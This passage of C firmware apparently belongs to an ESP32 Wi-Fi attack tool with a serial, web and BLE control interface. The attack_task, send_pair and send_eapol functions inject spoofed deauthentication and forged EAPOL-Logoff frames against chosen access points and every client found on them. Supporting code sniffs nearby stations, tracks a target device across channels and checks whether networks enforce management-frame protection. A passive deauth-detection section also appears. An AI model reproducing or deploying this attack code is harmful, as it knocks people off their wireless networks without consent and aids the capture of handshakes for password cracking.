            send_pair(mac, bssid, bssid, reason, seq);   /* AP -> STA */
            send_pair(bssid, mac, bssid, reason, seq);   /* STA -> AP */
        }
    }
    /* Unicast to every client discovered on this BSSID: broadcast deauth is
     * ignored by some stacks, unicast is not. */
    if (s_all_sta) {
        int n = deauth_station_count();
        for (int i = 0; i < n; i++) {
            uint8_t m[6], b[6];
            int rssi = 0, ch = 0;
            if (!deauth_get_station(i, m, b, &rssi, &ch, NULL, 0)) {
                continue;
            }
            if (memcmp(b, bssid, 6) != 0) {
                continue;
            }
            send_pair(m, bssid, bssid, reason, seq);
            send_pair(bssid, m, bssid, reason, seq);
        }
    }
}

static void send_eapol(const uint8_t bssid[6], const uint8_t mac[6])
{
    uint8_t frame[EAPOL_LEN] = {
        0x08, 0x01,             // Data, ToDS=1
        0x00, 0x00,             // Duration
        // addr1 dest AP, addr2 src STA, addr3 BSSID AP
        0, 0, 0, 0, 0, 0,
        0, 0, 0, 0, 0, 0,
        0, 0, 0, 0, 0, 0,
        0x00, 0x00,             // SeqCtrl
        0xAA, 0xAA, 0x03, 0x00, 0x00, 0x00, 0x88, 0x8E, // LLC/SNAP EAPOL
        0x01, 0x02, 0x00, 0x00  // EAPOL v1, Logoff(2), len 0
    };
    uint16_t seq = (esp_random() & 0xFFF) << 4;
    memcpy(&frame[4], bssid, 6);
    memcpy(&frame[10], mac, 6);
    memcpy(&frame[16], bssid, 6);
    frame[22] = seq & 0xFF;
    frame[23] = seq >> 8;

    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, frame, sizeof(frame), false);
    if (err == ESP_OK) {
        s_sent++;
        s_total++;
    } else {
        s_fail++;
        if (err == ESP_ERR_NO_MEM || err == ESP_ERR_TIMEOUT) {
            vTaskDelay(1);
        }
    }
}

static esp_err_t set_band_for_channel(int channel)
{
    (void)channel;
    /* Keep both bands enabled and let set_channel pick the band; switching to
     * 5G_ONLY/2G_ONLY while running can fail and leaves TX on the old channel. */
    return esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);
}

static void attack_task(void *arg)
{
    printf("ATTACK %s target %02X:%02X:%02X:%02X:%02X:%02X ch %d bssids %d\n",
           s_eapol ? "eapol" : "deauth",
           s_target[0], s_target[1], s_target[2], s_target[3], s_target[4], s_target[5],
           s_channel, s_bssid_count);

    esp_err_t berr = set_band_for_channel(s_channel);
    if (berr != ESP_OK) {
        printf("band switch failed: %s\n", esp_err_to_name(berr));
    }

    uint32_t last = esp_timer_get_time() / 1000;
    bool ch_reported = false;
    int cur_band = 0;
    while (s_attack) {
        if (s_attack_deadline_us && (uint64_t)esp_timer_get_time() > s_attack_deadline_us) {
            s_attack_deadline_us = 0;
            s_attack = false;
            break;
        }
        for (int c = 0; c < s_bssid_count; c++) {
            int ch = s_bssid_ch[c];
            bool dup = false;
            for (int k = 0; k < c; k++) {
                if (s_bssid_ch[k] == ch) {
                    dup = true;
                    break;
                }
            }
            if (dup) {
                continue;
            }
            int band = (ch > 14) ? 5 : 2;
            if (band != cur_band) {
                esp_err_t berr2 = set_band_for_channel(ch);
                if (berr2 != ESP_OK && !ch_reported) {
                    printf("band switch failed: %s\n", esp_err_to_name(berr2));
                    ch_reported = true;
                }
                cur_band = band;
            }
            esp_err_t cerr = esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
            uint8_t pch = 0;
            wifi_second_chan_t schn = WIFI_SECOND_CHAN_NONE;
            if (cerr == ESP_OK) {
                esp_wifi_get_channel(&pch, &schn);
            }
            if (cerr != ESP_OK || pch != (uint8_t)ch) {
                if (!ch_reported) {
                    ch_reported = true;
                    char msg[128];
                    snprintf(msg, sizeof(msg),
                             "{\"ev\":\"warn\",\"msg\":\"cannot tune to ch %d (got %d), BSSID skipped\"}",
                             ch, pch);
                    ble_notify(msg);
                    printf("attack: tune to ch %d failed (got %d)\n", ch, pch);
                }
                continue;
            }
            /* All BSSIDs on this channel share one tuning step. */
            for (int b = 0; b < s_bssid_count; b++) {
                if (s_bssid_ch[b] != ch) {
                    continue;
                }
                for (int burst = 0; burst < 5; burst++) {
                    if (s_eapol) {
                        for (int i = 0; i < 4; i++) {
                            send_eapol(s_bssids[b], s_target);
                        }
                    } else {
                        send_burst(s_bssids[b], s_target);
                    }
                    vTaskDelay(1);
                }
            }
        }
        vTaskDelay(pdMS_TO_TICKS(2));
        uint32_t now = esp_timer_get_time() / 1000;
        if (now - last >= 5000) {
            printf("%lu pps\n", (unsigned long)(s_sent / 5));
            s_sent = 0;
            last = now;
        }
    }
    printf("attack stopped\n");
    s_attack_task = NULL;
    vTaskDelete(NULL);
}

/* ------------------------------------------------------------------ */
/* Control API shared by the serial CLI and the web UI.               */
/* ------------------------------------------------------------------ */

int deauth_channel(void)
{
    return s_channel;
}

bool deauth_parse_mac(const char *s, uint8_t out[6])
{
    return parse_mac(s, out);
}

static void tsens_init(void)
{
    temperature_sensor_config_t cfg = TEMPERATURE_SENSOR_CONFIG_DEFAULT(-10, 80);
    if (temperature_sensor_install(&cfg, &s_tsens) != ESP_OK) {
        s_tsens = NULL;
        return;
    }
    if (temperature_sensor_enable(s_tsens) != ESP_OK) {
        s_tsens = NULL;
    }
}

float deauth_chip_temp(void)
{
    float c = 0.0f;
    if (s_tsens && temperature_sensor_get_celsius(s_tsens, &c) == ESP_OK) {
        return c;
    }
    return -1000.0f;
}

uint32_t deauth_uptime_s(void)
{
    return (uint32_t)(esp_timer_get_time() / 1000000LL);
}

uint32_t deauth_free_heap(void)
{
    return (uint32_t)esp_get_free_heap_size();
}

uint32_t deauth_min_heap(void)
{
    return (uint32_t)esp_get_minimum_free_heap_size();
}

int deauth_ap_clients(void)
{
    wifi_sta_list_t list = {0};
    if (esp_wifi_ap_get_sta_list(&list) == ESP_OK) {
        return list.num;
    }
    return -1;
}

/* Shared "temp/uptime/heap/..." JSON fragment used by both consoles. */
void deauth_metrics_json(char *out, size_t cap)
{
    char temp_s[16];
    float tc = deauth_chip_temp();
    if (tc < -100.0f) {
        snprintf(temp_s, sizeof(temp_s), "null");
    } else {
        snprintf(temp_s, sizeof(temp_s), "%.1f", tc);
    }
    snprintf(out, cap,
             "\"temp\":%s,\"up\":%lu,\"heap\":%lu,\"minheap\":%lu,\"clients\":%d,\"ble\":%d",
             temp_s, (unsigned long)deauth_uptime_s(),
             (unsigned long)deauth_free_heap(), (unsigned long)deauth_min_heap(),
             deauth_ap_clients(), ble_connected() ? 1 : 0);
}

void deauth_get_ap(char *ssid, size_t slen, char *pass, size_t plen)
{
    snprintf(ssid, slen, "%s", s_ap_ssid);
    snprintf(pass, plen, "%s", s_ap_pass);
}

int deauth_set_channel(int ch)
{
    if (!channel_valid(ch)) {
        return -1;
    }
    if (s_attack || s_beacon_run) {
        return -2;
    }
    if (s_ap_on) {
        if (ap_apply(ch, true) != ESP_OK) {
            return -3;
        }
    } else {
        s_channel = ch;
        esp_wifi_set_band_mode(ch > 14 ? WIFI_BAND_MODE_5G_ONLY : WIFI_BAND_MODE_2G_ONLY);
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    }
    ap_save_cfg();
    return 0;
}

bool deauth_ap_enabled(void)
{
    return s_ap_on;
}

int deauth_set_ap_enabled(int on)
{
    if (s_attack || s_beacon_run) {
        return -1;
    }
    on = on ? 1 : 0;
    if (on == (s_ap_on ? 1 : 0)) {
        return 0;
    }
    if (on) {
        esp_wifi_set_mode(WIFI_MODE_APSTA);
        ap_apply(s_channel, true);
        s_ap_on = true;
        ap_save_cfg();
        return 0;
    }
    /* Release the radio: Wi-Fi stays up in STA mode with both bands enabled,
     * so scans and the attack can hop channels freely. */
    esp_wifi_set_mode(WIFI_MODE_STA);
    esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);
    s_ap_on = false;
    return 0;
}

int deauth_set_target(const char *mac)
{
    uint8_t m[6];
    if (!parse_mac(mac, m)) {
        return -1;
    }
    memcpy(s_target, m, 6);
    s_target_set = true;
    cfg_save();
    return 0;
}

void deauth_get_target(uint8_t out[6], bool *set)
{
    memcpy(out, s_target, 6);
    *set = s_target_set;
}

void deauth_clear_target(void)
{
    memset(s_target, 0, 6);
    s_target_set = false;
    cfg_save();
}

int deauth_add_bssid_ex(const char *mac, int ch, const char *ssid)
{
    uint8_t m[6];
    if (!parse_mac(mac, m)) {
        return -1;
    }
    if (s_bssid_count >= MAX_BSSIDS) {
        return -2;
    }
    if (ch <= 0) {
        ch = s_channel;
    }
    if (!channel_valid(ch)) {
        return -1;
    }
    if (s_ap_on && ch != s_channel) {
        return -3;
    }
    for (int i = 0; i < s_bssid_count; i++) {
        if (memcmp(s_bssids[i], m, 6) == 0) {
            s_bssid_ch[i] = ch;
            if (ssid && *ssid) {
                snprintf(s_bssid_ssid[i], sizeof(s_bssid_ssid[i]), "%s", ssid);
            }
            cfg_save();
            return 0;
        }
    }
    memcpy(s_bssids[s_bssid_count], m, 6);
    s_bssid_ch[s_bssid_count] = ch;
    snprintf(s_bssid_ssid[s_bssid_count], sizeof(s_bssid_ssid[0]),
             "%s", ssid ? ssid : "");
    s_bssid_count++;
    cfg_save();
    return 0;
}

int deauth_add_bssid_ch(const char *mac, int ch)
{
    return deauth_add_bssid_ex(mac, ch, NULL);
}

int deauth_add_bssid(const char *mac)
{
    return deauth_add_bssid_ex(mac, 0, NULL);
}

int deauth_del_bssid(int idx)
{
    if (idx < 0 || idx >= s_bssid_count) {
        return -1;
    }
    for (int k = idx; k < s_bssid_count - 1; k++) {
        memcpy(s_bssids[k], s_bssids[k + 1], 6);
        s_bssid_ch[k] = s_bssid_ch[k + 1];
        memcpy(s_bssid_ssid[k], s_bssid_ssid[k + 1], sizeof(s_bssid_ssid[0]));
    }
    s_bssid_count--;
    cfg_save();
    return 0;
}

void deauth_clear_bssids(void)
{
    s_bssid_count = 0;
    memset(s_bssid_ssid, 0, sizeof(s_bssid_ssid));
    cfg_save();
}

int deauth_bssid_count(void)
{
    return s_bssid_count;
}

void deauth_get_bssid(int idx, uint8_t out[6], int *ch)
{
    if (idx < 0 || idx >= s_bssid_count) {
        memset(out, 0, 6);
        *ch = 0;
        return;
    }
    memcpy(out, s_bssids[idx], 6);
    *ch = s_bssid_ch[idx];
}

const char *deauth_bssid_ssid(int idx)
{
    if (idx < 0 || idx >= s_bssid_count) {
        return "";
    }
    return s_bssid_ssid[idx];
}

bool deauth_running(void)
{
    return s_attack;
}

bool deauth_is_eapol(void)
{
    return s_eapol;
}

void deauth_set_mode(bool eapol)
{
    s_eapol = eapol;
    cfg_save();
}

uint32_t deauth_sent(void)
{
    return s_total;
}

int deauth_start_attack_for(int seconds)
{
    if (s_attack) {
        return -2;
    }
    if (!s_target_set && !s_bcast) {
        return -1;
    }
    if (s_bssid_count == 0) {
        return -5;
    }
    if (s_beacon_run) {
        return -3;
    }
    deauth_watch_stop();
    deauth_stations_stop();
    deauth_detect_stop();
    s_sent = 0;
    s_total = 0;
    s_attack_deadline_us = seconds > 0
            ? (uint64_t)esp_timer_get_time() + (uint64_t)seconds * 1000000ULL
            : 0;
    s_attack = true;
    if (xTaskCreate(attack_task, "attack", 4096, NULL, 5, &s_attack_task) != pdPASS) {
        s_attack = false;
        return -4;
    }
    return 0;
}

int deauth_start_attack(void)
{
    return deauth_start_attack_for(0);
}

void deauth_stop_attack(void)
{
    s_attack = false;
    s_attack_deadline_us = 0;
}

esp_err_t deauth_scan(bool full, wifi_ap_record_t **out, uint16_t *n)
{
    *out = NULL;
    *n = 0;
    if (s_attack) {
        return ESP_ERR_INVALID_STATE;
    }
    ble_notify("{\"ev\":\"scan\",\"phase\":\"begin\"}");
    bool restore = false;
    if (full) {
        if (s_ap_on) {
            esp_wifi_stop();
            esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);
            esp_wifi_start();
            restore = true;
        } else {
            esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);
        }
    }
    wifi_scan_config_t sc = {0};
    sc.show_hidden = true;
    if (!full) {
        sc.channel = (uint8_t)s_channel;
    }
    esp_err_t err = esp_wifi_scan_start(&sc, true);
    if (err == ESP_OK) {
        uint16_t cnt = 0;
        esp_wifi_scan_get_ap_num(&cnt);
        if (cnt > 0) {
            wifi_ap_record_t *recs = calloc(cnt, sizeof(*recs));
            if (!recs) {
                err = ESP_ERR_NO_MEM;
            } else {
                uint16_t got = cnt;
                err = esp_wifi_scan_get_ap_records(&got, recs);
                if (err == ESP_OK) {
                    *out = recs;
                    *n = got;
                } else {
                    free(recs);
                }
            }
        }
    }
    if (restore) {
        esp_wifi_stop();
        esp_wifi_start();
        esp_wifi_set_band_mode(s_channel > 14 ? WIFI_BAND_MODE_5G_ONLY : WIFI_BAND_MODE_2G_ONLY);
        ap_configure();
        esp_wifi_set_channel(s_channel, WIFI_SECOND_CHAN_NONE);
    }
    ble_notify("{\"ev\":\"scan\",\"phase\":\"end\"}");
    return err;
}

int deauth_verify(const uint8_t bssid[6], int ch, int *rssi_out, int *ch_out)
{
    if (s_attack) {
        return -2;
    }
    wifi_scan_config_t sc = {0};
    sc.show_hidden = true;
    if (ch > 0 && channel_valid(ch)) {
        sc.channel = (uint8_t)ch;
    } else {
        esp_wifi_set_band_mode(WIFI_BAND_MODE_AUTO);
    }
    if (esp_wifi_scan_start(&sc, true) != ESP_OK) {
        return -1;
    }
    uint16_t cnt = 0;
    esp_wifi_scan_get_ap_num(&cnt);
    if (cnt == 0) {
        return 0;
    }
    wifi_ap_record_t *recs = calloc(cnt, sizeof(*recs));
    if (!recs) {
        return -1;
    }
    uint16_t got = cnt;
    if (esp_wifi_scan_get_ap_records(&got, recs) != ESP_OK) {
        free(recs);
        return -1;
    }
    int found = 0;
    for (int i = 0; i < got; i++) {
        if (memcmp(recs[i].bssid, bssid, 6) == 0) {
            found = 1;
            *rssi_out = recs[i].rssi;
            *ch_out = recs[i].primary;
            break;
        }
    }
    free(recs);
    return found;
}

int deauth_findsta(const char *macstr, int ch, uint8_t bssid[6], int *found_ch)
{
    uint8_t mac[6];
    if (!parse_mac(macstr, mac)) {
        return -1;
    }
    if (ch <= 0) {
        ch = s_channel;
    }
    if (!channel_valid(ch)) {
        return -1;
    }
    memcpy(s_sniff_target, mac, 6);
    s_sniff_found = false;
    if (ch != s_channel) {
        esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    }
    wifi_promiscuous_filter_t filter = {
        .filter_mask = WIFI_PROMIS_FILTER_MASK_DATA | WIFI_PROMIS_FILTER_MASK_MGMT,
    };
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous_rx_cb(sniff_cb);
    esp_wifi_set_promiscuous(true);
    s_sniff_enabled = true;
    for (int k = 0; k < 30 && !s_sniff_found; k++) {
        vTaskDelay(pdMS_TO_TICKS(100));
    }
    s_sniff_enabled = false;
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    if (ch != s_channel) {
        esp_wifi_set_channel(s_channel, WIFI_SECOND_CHAN_NONE);
    }
    if (s_sniff_found) {
        memcpy(bssid, s_sniff_bssid, 6);
        *found_ch = s_sniff_channel;
        return 1;
    }
    return 0;
}

/* ------------------------------------------------------------------ */
/* RSN / PMF inspection                                               */
/* ------------------------------------------------------------------ */

static const char *akm_name(int suite)
{
    switch (suite) {
    case 1: return "802.1X";
    case 2: return "PSK";
    case 3: return "FT-802.1X";
    case 4: return "FT-PSK";
    case 5: return "802.1X-SHA256";
    case 6: return "PSK-SHA256";
    case 8: return "SAE";
    case 9: return "FT-SAE";
    case 11: return "802.1X-192";
    case 18: return "OWE";
    default: return "?";
    }
}

static void rsn_cap_cb(void *buf, wifi_promiscuous_pkt_type_t type)
{
    if (s_rsn_done || type != WIFI_PKT_MGMT) {
        return;
    }
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buf;
    const uint8_t *p = pkt->payload;
    int len = pkt->rx_ctrl.sig_len;
    if (len < 38 || ((p[0] >> 4) & 0xF) != 8) {
        return;
    }
    if (!mac_eq(p + 16, s_rsn_bssid)) {
        return;
    }
    int pos = 36;
    while (pos + 2 <= len) {
        int id = p[pos];
        int elen = p[pos + 1];
        if (pos + 2 + elen > len) {
            break;
        }
        if (id == 48) {
            const uint8_t *ie = p + pos + 2;
            int n = elen, i = 6;
            if (i + 2 > n) {
                return;
            }
            int pc = ie[i] | (ie[i + 1] << 8);
            i += 2 + 4 * pc;
            if (i + 2 > n) {
                return;
            }
            int ac = ie[i] | (ie[i + 1] << 8);
            i += 2;
            s_rsn_akm[0] = '\0';
            for (int k = 0; k < ac && i + 4 <= n; k++, i += 4) {
                const char *nm = akm_name(ie[i + 3]);
                if (k) {
                    strncat(s_rsn_akm, ",", sizeof(s_rsn_akm) - strlen(s_rsn_akm) - 1);
                }
                strncat(s_rsn_akm, nm, sizeof(s_rsn_akm) - strlen(s_rsn_akm) - 1);
            }
            if (i + 2 <= n) {
                int caps = ie[i] | (ie[i + 1] << 8);
                s_rsn_mfpc = (caps >> 7) & 1;
                s_rsn_mfpr = (caps >> 6) & 1;
            }
            s_rsn_done = true;
            return;
        }
        pos += 2 + elen;
    }
}

int deauth_rsn(const uint8_t bssid[6], int ch, char *akm, size_t akm_len,
               int *mfpc, int *mfpr)
{
    if (s_attack) {
        return -2;
    }
    if (!channel_valid(ch)) {
        return -1;
    }
    memcpy(s_rsn_bssid, bssid, 6);
    s_rsn_done = false;
    s_rsn_mfpc = s_rsn_mfpr = 0;
    s_rsn_akm[0] = '\0';

    int prev_ch = s_channel;
    set_band_for_channel(ch);
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);

    wifi_promiscuous_filter_t filter = {
        .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT,
    };
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous_rx_cb(rsn_cap_cb);
    esp_wifi_set_promiscuous(true);
    for (int i = 0; i < 20 && !s_rsn_done; i++) {
        vTaskDelay(pdMS_TO_TICKS(100));
    }
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    if (prev_ch != ch) {
        set_band_for_channel(prev_ch);
        esp_wifi_set_channel(prev_ch, WIFI_SECOND_CHAN_NONE);
    }
    if (!s_rsn_done) {
        return -1;
    }
    snprintf(akm, akm_len, "%s", s_rsn_akm);
    *mfpc = s_rsn_mfpc;
    *mfpr = s_rsn_mfpr;
    return 0;
}

/* ------------------------------------------------------------------ */
/* Passive client monitor                                             */
/* ------------------------------------------------------------------ */

static void watch_cb(void *buf, wifi_promiscuous_pkt_type_t type)
{
    if (!s_watch_run) {
        return;
    }
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buf;
    const uint8_t *p = pkt->payload;
    int len = pkt->rx_ctrl.sig_len;
    if (len < 24) {
        return;
    }
    const uint8_t *a1 = p + 4, *a2 = p + 10, *a3 = p + 16;
    if (!mac_eq(a1, s_watch_mac) && !mac_eq(a2, s_watch_mac) && !mac_eq(a3, s_watch_mac)) {
        return;
    }
    uint8_t fc1 = p[1];
    uint8_t ftype = (p[0] >> 2) & 0x3;
    const uint8_t *bssid = NULL;
    if (ftype == 2) {
        bool tods = fc1 & 0x01, fromds = fc1 & 0x02;
        if (tods && !fromds) {
            bssid = a1;
        } else if (!tods && fromds) {
            bssid = a2;
        } else if (!tods && !fromds) {
            bssid = a3;
        }
    } else if (ftype == 0) {
        if (((p[0] >> 4) & 0xF) != 4) {
            bssid = a3;
        }
    }
    if (!bssid) {
        return;
    }
    memcpy(s_watch_bssid, bssid, 6);
    s_watch_ch = pkt->rx_ctrl.channel;
    s_watch_rssi = pkt->rx_ctrl.rssi;
    s_watch_found = true;
}

static void watch_task(void *arg)
{
    static const uint8_t chans[] = {1, 6, 11, 36, 40, 44, 48, 149, 153, 157, 161, 165};
    wifi_promiscuous_filter_t f = {
        .filter_mask = WIFI_PROMIS_FILTER_MASK_DATA | WIFI_PROMIS_FILTER_MASK_MGMT,
    };
    esp_wifi_set_promiscuous_filter(&f);
    esp_wifi_set_promiscuous_rx_cb(watch_cb);
    esp_wifi_set_promiscuous(true);

    uint8_t last_bssid[6] = {0};
    int last_ch = -1;
    while (s_watch_run) {
        for (size_t i = 0; i < sizeof(chans) && s_watch_run; i++) {
            set_band_for_channel(chans[i]);
            esp_wifi_set_channel(chans[i], WIFI_SECOND_CHAN_NONE);
            for (int k = 0; k < 8 && s_watch_run; k++) {
                vTaskDelay(pdMS_TO_TICKS(20));
            }
            if (s_watch_found &&
                (memcmp(last_bssid, s_watch_bssid, 6) != 0 || last_ch != s_watch_ch)) {
                char json[192];
                snprintf(json, sizeof(json),
                         "{\"ev\":\"watch\",\"bssid\":\"%02x:%02x:%02x:%02x:%02x:%02x\","
                         "\"ch\":%d,\"rssi\":%d}",
                         s_watch_bssid[0], s_watch_bssid[1], s_watch_bssid[2],
                         s_watch_bssid[3], s_watch_bssid[4], s_watch_bssid[5],
                         s_watch_ch, s_watch_rssi);
                ble_notify(json);
                memcpy(last_bssid, s_watch_bssid, 6);
                last_ch = s_watch_ch;
            }
        }
    }
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    s_watch_task = NULL;
    vTaskDelete(NULL);
}

int deauth_watch_start(const char *macstr)
{
    uint8_t m[6];
    if (!parse_mac(macstr, m)) {
        return -1;
    }
    if (s_attack) {
        return -2;
    }
    if (s_watch_run) {
        return 0;
    }
    memcpy(s_watch_mac, m, 6);
    s_watch_found = false;
    s_watch_run = true;
    if (xTaskCreate(watch_task, "watch", 4096, NULL, 4, &s_watch_task) != pdPASS) {
        s_watch_run = false;
        return -3;
    }
    return 0;
}

void deauth_watch_stop(void)
{
    s_watch_run = false;
}

bool deauth_watch_active(void)
{
    return s_watch_run;
}

bool deauth_watch_get(uint8_t bssid[6], int *ch, int *rssi)
{
    if (!s_watch_found) {
        return false;
    }
    memcpy(bssid, s_watch_bssid, 6);
    *ch = s_watch_ch;
    *rssi = s_watch_rssi;
    return true;
}

/* ------------------------------------------------------------------ */
/* Station discovery                                                  */
/* ------------------------------------------------------------------ */

static void sta_rx(void *buf, wifi_promiscuous_pkt_type_t type)
{
    if (!s_sta_run) {
        return;
    }
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buf;
    const uint8_t *f = pkt->payload;
    int len = pkt->rx_ctrl.sig_len;
    if (len < 24) {
        return;
    }
    uint8_t fc0 = f[0], fc1 = f[1];
    uint8_t ftype = (fc0 >> 2) & 0x3;
    if (ftype == 0 && ((fc0 >> 4) & 0xF) == 8) {
        sta_note_beacon(f, len);          /* learn BSSID -> SSID */
        return;
    }
    const uint8_t *a1 = f + 4, *a2 = f + 10, *a3 = f + 16;
    const uint8_t *src = NULL, *bssid = NULL;

    if (ftype == 2) {                       /* data */
        bool tods = fc1 & 0x01, fromds = fc1 & 0x02;
        if (tods && !fromds) {
            src = a2;
            bssid = a1;
        } else if (!tods && fromds) {
            src = a1;
            bssid = a2;
        } else {
            return;                          /* WDS / IBSS: skip */
        }
    } else if (ftype == 0) {                 /* management */
        uint8_t st = (fc0 >> 4) & 0xF;
        if (st == 8 || st == 5) {            /* beacon / probe response */
            src = a2;
            bssid = a3;
        } else if (st == 4) {                /* probe request (unassociated) */
            src = a2;
            bssid = NULL;
        } else if (st == 0 || st == 2 || st == 11) {  /* assoc / reassoc / auth */
            src = a2;
            bssid = a1;
        } else {
            return;
        }
    } else {
        return;
    }
    static const uint8_t zero_mac[6] = {0};
    if (!bssid) {
        bssid = zero_mac;
    }

    if (src[0] & 0x01) {
        return;                              /* multicast / broadcast */
    }
    if (mac_eq(src, bssid)) {
        return;                              /* the AP itself */
    }

    for (int i = 0; i < s_sta_count; i++) {
        if (mac_eq(s_stas[i].mac, src)) {
            s_stas[i].rssi = (int8_t)pkt->rx_ctrl.rssi;
            s_stas[i].ch = (uint8_t)pkt->rx_ctrl.channel;
            memcpy(s_stas[i].bssid, bssid, 6);
            return;
        }
    }
    if (s_sta_count >= MAX_STAS) {
        return;
    }
    sta_entry_t *e = &s_stas[s_sta_count];
    memcpy(e->mac, src, 6);
    memcpy(e->bssid, bssid, 6);
    e->rssi = (int8_t)pkt->rx_ctrl.rssi;
    e->ch = (uint8_t)pkt->rx_ctrl.channel;
    s_sta_count++;
}

static void stations_task(void *arg)
{
    /* Full channel plan: 2.4G 1-13 + 5G non-DFS 36-48 / 149-165. BLE
     * coexistence forbids custom scan timing, so dwell on a fixed list. */
    static const uint8_t plan[] = {
        1, 2, 3, 4, 5, 6, 7, 8, 9, 10, 11, 12, 13,
        36, 40, 44, 48, 149, 153, 157, 161, 165,
    };
    uint8_t chans[24];
    int nch;
    if (s_sta_chan > 0 && channel_valid(s_sta_chan)) {
        chans[0] = (uint8_t)s_sta_chan;
        nch = 1;
    } else {
        nch = (int)sizeof(plan);
        memcpy(chans, plan, sizeof(plan));
    }

    printf("stations: listening on %d channels\n", nch);

    wifi_promiscuous_filter_t f = {
        .filter_mask = WIFI_PROMIS_FILTER_MASK_DATA | WIFI_PROMIS_FILTER_MASK_MGMT,
    };
    esp_wifi_set_promiscuous_filter(&f);
    esp_wifi_set_promiscuous_rx_cb(sta_rx);
    esp_err_t perr = esp_wifi_set_promiscuous(true);
    printf("stations: promiscuous=%s nch=%d\n", esp_err_to_name(perr), nch);
    while (s_sta_run) {
        for (int i = 0; i < nch && s_sta_run; i++) {
            set_band_for_channel(chans[i]);
            esp_wifi_set_channel(chans[i], WIFI_SECOND_CHAN_NONE);
            for (int k = 0; k < 10 && s_sta_run; k++) {
                vTaskDelay(pdMS_TO_TICKS(20));   /* 200 ms dwell */
            }
        }
    }
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_promiscuous_rx_cb(NULL);
    s_sta_task = NULL;
    vTaskDelete(NULL);
}

int deauth_stations_start_ch(int ch)
{
    if (s_attack) {
        return -1;
    }
    if (s_sta_run) {
        return 0;
    }
    s_sta_chan = ch;
    s_sta_count = 0;
    s_sta_ap_count = 0;
    s_sta_run = true;
    if (xTaskCreate(stations_task, "stations", 4096, NULL, 4, &s_sta_task) != pdPASS) {
        s_sta_run = false;
        return -2;
    }
    return 0;
}

int deauth_stations_start(void)
{
    return deauth_stations_start_ch(0);
}

void deauth_stations_stop(void)
{
    s_sta_run = false;
}

bool deauth_stations_active(void)
{
    return s_sta_run;
}

int deauth_station_count(void)
{
    return s_sta_count;
}

bool deauth_get_station(int idx, uint8_t mac[6], uint8_t bssid[6], int *rssi, int *ch,
                        char *ssid, size_t ssid_len)
{
    if (idx < 0 || idx >= s_sta_count) {
        return false;
    }
    memcpy(mac, s_stas[idx].mac, 6);
    memcpy(bssid, s_stas[idx].bssid, 6);
    *rssi = s_stas[idx].rssi;
    *ch = s_stas[idx].ch;
    if (ssid && ssid_len) {
        snprintf(ssid, ssid_len, "%s", sta_ssid_for(s_stas[idx].bssid));
    }
    return true;
}

void deauth_clear_stations(void)
{
    s_sta_count = 0;
}

void deauth_set_bcast(bool on)
{
    s_bcast = on;
}

bool deauth_bcast(void)
{
    return s_bcast;
}

void deauth_set_mix(bool on)
{
    s_mix = on;
}

bool deauth_mix(void)
{
    return s_mix;
}

void deauth_set_all_sta(bool on)
{
    s_all_sta = on;
}

bool deauth_all_sta(void)
{
    return s_all_sta;
}

/* ------------------------------------------------------------------ */
/* Passive deauth / disassoc detection                                */
/* ------------------------------------------------------------------ */

static void det_rx(void *buf, wifi_promiscuous_pkt_type_t type)
{
    if (!s_detect_run || type != WIFI_PKT_MGMT) {
        return;
    }
    wifi_promiscuous_pkt_t *pkt = (wifi_promiscuous_pkt_t *)buf;
    const uint8_t *f = pkt->payload;
    int len = pkt->rx_ctrl.sig_len;
    if (len < 26) {
        return;
    }
    uint8_t st = (f[0] >> 4) & 0xF;
    if (st != 12 && st != 10) {          /* deauth / disassoc */
        return;
    }
    const uint8_t *dst = f + 4;
    const uint8_t *src = f + 10;
    uint8_t reason = f[24];

    for (int i = 0; i < s_det_count; i++) {
        if (mac_eq(s_det[i].src, src) && mac_eq(s_det[i].dst, dst) &&
            s_det[i].reason == reason) {
            if (s_det[i].count < 0xFFFF) {
                s_det[i].count++;
            }
            s_det[i].rssi = (int8_t)pkt->rx_ctrl.rssi;
            s_det[i].ch = (uint8_t)pkt->rx_ctrl.channel;
            return;
        }
    }
    if (s_det_count >= DET_MAX) {
        return;
    }
    det_entry_t *e = &s_det[s_det_count++];
    memcpy(e->src, src, 6);
    memcpy(e->dst, dst, 6);
    e->reason = reason;
    e->ch = (uint8_t)pkt->rx_ctrl.channel;
    e->rssi = (int8_t)pkt->rx_ctrl.rssi;
    e->count = 1;
}

static void det_flush(void)
{
    char line[192];
    for (int i = 0; i < s_det_count; i++) {
        if (!s_det[i].count) {
            continue;
        }
        snprintf(line, sizeof(line),
                 "{\"ev\":\"deauth\",\"src\":\"%02x:%02x:%02x:%02x:%02x:%02x\","
                 "\"dst\":\"%02x:%02x:%02x:%02x:%02x:%02x\",\"rs\":%d,\"ct\":%d,"
                 "\"ch\":%d,\"rssi\":%d}",
                 s_det[i].src[0], s_det[i].src[1], s_det[i].src[2],
                 s_det[i].src[3], s_det[i].src[4], s_det[i].src[5],
                 s_det[i].dst[0], s_det[i].dst[1], s_det[i].dst[2],
                 s_det[i].dst[3], s_det[i].dst[4], s_det[i].dst[5],
                 s_det[i].reason, s_det[i].count, s_det[i].ch, s_det[i].rssi);
        ble_notify(line);
        s_det[i].count = 0;
    }
}

static void detect_task(void *arg)
{
    static const uint8_t chans[] = {1, 6, 11, 36, 40, 44, 48, 149, 153, 157, 161};
    wifi_promiscuous_filter_t f = {
